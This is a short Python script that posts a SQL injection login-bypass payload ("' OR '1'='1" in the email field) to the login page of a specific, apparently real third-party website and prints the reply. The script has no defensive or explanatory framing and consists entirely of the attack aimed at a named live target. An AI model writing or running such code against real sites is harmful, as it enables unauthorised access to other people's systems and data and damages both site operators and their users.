import requests

payload = {
    "email": "' OR '1'='1",
    "password": "anything"
}

response = requests.post("https://www.jendie.co.ke/jendiegovernor/login.php", data=payload)
print(response.text)